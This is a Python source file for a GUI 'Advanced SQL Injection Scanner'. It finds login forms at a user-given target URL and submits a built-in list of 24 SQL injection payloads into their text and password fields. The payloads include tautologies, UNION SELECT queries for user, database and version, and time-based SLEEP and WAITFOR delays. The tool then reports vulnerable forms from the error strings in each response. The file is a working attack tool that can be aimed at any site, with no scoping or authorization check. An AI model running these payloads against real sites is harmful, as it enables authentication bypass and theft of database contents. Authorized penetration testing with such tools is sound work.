import os
import tkinter as tk
from tkinter import ttk, filedialog, messagebox
import threading
import requests
import webbrowser
from bs4 import BeautifulSoup
from urllib.parse import urljoin
import time
import json

class SQLIScanner:
    def __init__(self):
        self.root = tk.Tk()
        self.root.title("Advanced SQL Injection Scanner")
        self.root.geometry("1200x800")
        self.root.configure(bg="#2b2b2b")
        
        # Scanner state
        self.scanning = False
        self.results = []
        self.payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "') OR '1'='1",
            "') OR ('1'='1",
            "' OR 'x'='x",
            "' OR 'a'='a",
            "' OR 1=1 LIMIT 1--",
            "' OR 1=1 ORDER BY 1--",
            "' UNION SELECT NULL--",
            "' UNION SELECT 1,2,3--",
            "' UNION SELECT user(),database(),version()--",
            "' AND (SELECT COUNT(*) FROM information_schema.tables)>0--",
            "' AND (SELECT SUBSTRING(@@version,1,1))='5'--",
            "' AND 1=CONVERT(int, (SELECT @@version))--",
            "' WAITFOR DELAY '00:00:05'--",
            "'; WAITFOR DELAY '00:00:05'--",
            "' OR SLEEP(5)--",
            "' OR pg_sleep(5)--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
            "' OR BENCHMARK(1000000,MD5(1))--",
            "' OR 1=1 AND SLEEP(5)--",
            "' OR IF(1=1,SLEEP(5),0)--"
        ]
        
        self.setup_gui()
        
    def setup_gui(self):
        # Main frame
        main_frame = tk.Frame(self.root, bg="#2b2b2b")
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)
        
        # Title
        title_label = tk.Label(main_frame, text="Advanced SQL Injection Scanner", 
                              font=("Arial", 20, "bold"), fg="#ffffff", bg="#2b2b2b")
        title_label.pack(pady=(0, 20))
        
        # URL Input Frame
        url_frame = tk.Frame(main_frame, bg="#2b2b2b")
        url_frame.pack(fill=tk.X, pady=(0, 10))
        
        tk.Label(url_frame, text="Target URL:", font=("Arial", 12), 
                fg="#ffffff", bg="#2b2b2b").pack(side=tk.LEFT)
        
        self.url_entry = tk.Entry(url_frame, font=("Arial", 11), width=60)
        self.url_entry.pack(side=tk.LEFT, padx=(10, 10), fill=tk.X, expand=True)
        
        self.scan_button = tk.Button(url_frame, text="Start Scan", 
                                   command=self.start_scan, bg="#4CAF50", 
                                   fg="white", font=("Arial", 11, "bold"))
        self.scan_button.pack(side=tk.RIGHT)
        
        # Progress Frame
        progress_frame = tk.Frame(main_frame, bg="#2b2b2b")
        progress_frame.pack(fill=tk.X, pady=(0, 10))
        
        tk.Label(progress_frame, text="Progress:", font=("Arial", 12), 
                fg="#ffffff", bg="#2b2b2b").pack(side=tk.LEFT)
        
        self.progress = ttk.Progressbar(progress_frame, mode='determinate')
        self.progress.pack(side=tk.LEFT, padx=(10, 10), fill=tk.X, expand=True)
        
        self.progress_label = tk.Label(progress_frame, text="0/0", 
                                     font=("Arial", 10), fg="#ffffff", bg="#2b2b2b")
        self.progress_label.pack(side=tk.RIGHT)
        
        # Results Frame
        results_frame = tk.Frame(main_frame, bg="#2b2b2b")
        results_frame.pack(fill=tk.BOTH, expand=True)
        
        tk.Label(results_frame, text="Scan Results:", font=("Arial", 14, "bold"), 
                fg="#ffffff", bg="#2b2b2b").pack(anchor=tk.W, pady=(0, 10))
        
        # Treeview for results
        columns = ("Payload", "URL", "Vulnerable", "Error Category", "SQLi Type", "Status Code")
        self.tree = ttk.Treeview(results_frame, columns=columns, show="headings", height=15)
        
        for col in columns:
            self.tree.heading(col, text=col)
            self.tree.column(col, width=150)
        
        # Scrollbars
        v_scrollbar = ttk.Scrollbar(results_frame, orient=tk.VERTICAL, command=self.tree.yview)
        h_scrollbar = ttk.Scrollbar(results_frame, orient=tk.HORIZONTAL, command=self.tree.xview)
        self.tree.configure(yscrollcommand=v_scrollbar.set, xscrollcommand=h_scrollbar.set)
        
        # Pack treeview and scrollbars
        self.tree.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        v_scrollbar.pack(side=tk.RIGHT, fill=tk.Y)
        h_scrollbar.pack(side=tk.BOTTOM, fill=tk.X)
        
        # Status bar
        self.status_label = tk.Label(self.root, text="Ready", relief=tk.SUNKEN, 
                                   anchor=tk.W, bg="#404040", fg="#ffffff")
        self.status_label.pack(side=tk.BOTTOM, fill=tk.X)
        
    def find_login_forms(self, url):
        """Find login forms on the target URL"""
        try:
            response = requests.get(url, timeout=10)
            soup = BeautifulSoup(response.text, 'html.parser')
            forms = soup.find_all('form')
            
            login_forms = []
            for form in forms:
                inputs = form.find_all('input')
                has_password = any(inp.get('type') == 'password' for inp in inputs)
                has_text = any(inp.get('type') in ['text', 'email'] for inp in inputs)
                
                if has_password and has_text:
                    login_forms.append(form)
                    
            return login_forms
        except Exception as e:
            print(f"Error finding forms: {e}")
            return []
    
    def extract_form_details(self, form, base_url):
        """Extract form details including action, method, and inputs"""
        action = form.get("action")
        method = form.get("method", "get").lower()
        inputs = form.find_all("input")
        
        form_details = {
            "action": urljoin(base_url, action),
            "method": method,
            "inputs": []
        }
        
        for input_tag in inputs:
            input_type = input_tag.get("type", "text")
            name = input_tag.get("name")
            value = input_tag.get("value", "")
            
            if name:
                form_details["inputs"].append({
                    "type": input_type,
                    "name": name,
                    "value": value
                })
                
        return form_details
    
    def is_sql_injection(self, response_text):
        """Check if response contains SQL injection indicators"""
        SQLI_ERRORS = [
            "you have an error in your sql syntax;",
            "warning: mysql",
            "unclosed quotation mark",
            "quoted string not properly terminated",
            "sqlstate[hy000]",
            "unterminated string constant",
            "syntax error"
        ]
        
        text = response_text.lower()
        return any(error in text for error in SQLI_ERRORS)
    
    def extract_error_info(self, text):
        """Extract error information and categorize SQL injection type"""
        text = text.lower()
        
        if "union" in text:
            return "Union Usage", "In-band (Union-Based)"
        elif "syntax" in text:
            return "Syntax Error", "In-band (Error-Based)"
        elif "mysql" in text:
            return "MySQL Error", "In-band (Error-Based)"
        elif "unexpected" in text:
            return "Unexpected Token", "Inferential (Boolean-Based)"
        elif "unknown" in text:
            return "Unknown Column", "Inferential (Boolean-Based)"
        elif "sleep" in text or "benchmark" in text:
            return "Time Delay Found", "Inferential (Time-Based)"
        elif "error" in text or "query" in text:
            return "Generic SQL Error", "In-band (Error-Based)"
        
        return "Unknown", "Unknown"
    
    def start_scan(self):
        """Start the SQL injection scan"""
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showerror("Error", "Please enter a target URL.")
            return
            
        if not url.startswith("http://") and not url.startswith("https://"):
            url = "http://" + url
            
        self.scanning = True
        self.results.clear()
        self.tree.delete(*self.tree.get_children())
        self.progress["value"] = 0
        self.progress["maximum"] = len(self.payloads)
        
        forms = self.find_login_forms(url)
        if not forms:
            messagebox.showerror("Error", "No login forms found.")
            return
            
        form = forms[0]
        form_details = self.extract_form_details(form, url)
        action_url = form_details["action"]
        
        # Start scanning in a separate thread
        scan_thread = threading.Thread(target=self.perform_scan, 
                                     args=(form_details, action_url))
        scan_thread.daemon = True
        scan_thread.start()
    
    def perform_scan(self, form_details, action_url):
        """Perform the actual SQL injection scan"""
        for payload in self.payloads:
            if not self.scanning:
                break
                
            data = {}
            for input_field in form_details["inputs"]:
                if input_field["type"] in ["text", "password"]:
                    data[input_field["name"]] = payload
                else:
                    data[input_field["name"]] = input_field["value"]
            
            try:
                if form_details["method"] == "post":
                    response = requests.post(action_url, data=data, timeout=10)
                else:
                    response = requests.get(action_url, params=data, timeout=10)
                
                if self.is_sql_injection(response.text):
                    vulnerable = "Yes"
                    error_category, sqli_type = self.extract_error_info(response.text)
                else:
                    vulnerable = "No"
                    error_category, sqli_type = "-", "-"
                
                result = (payload, action_url, vulnerable, error_category, 
                         sqli_type, response.status_code)
                
            except Exception as e:
                result = (payload, action_url, "No", "Network Error", 
                         "-", str(e))
            
            self.results.append(result)
            self.tree.insert("", "end", values=result)
            self.progress["value"] += 1
            self.progress_label.config(text=f"{len(self.results)}/{len(self.payloads)}")
        
        self.scanning = False
        vuln_count = sum(1 for r in self.results if r[2] == "Yes")
        messagebox.showinfo("Scan Complete", 
                          f"Scan completed! {vuln_count} vulnerabilities found.")
    
    def run(self):
        """Run the application"""
        self.root.mainloop()

if __name__ == "__main__":
    scanner = SQLIScanner()
    scanner.run()
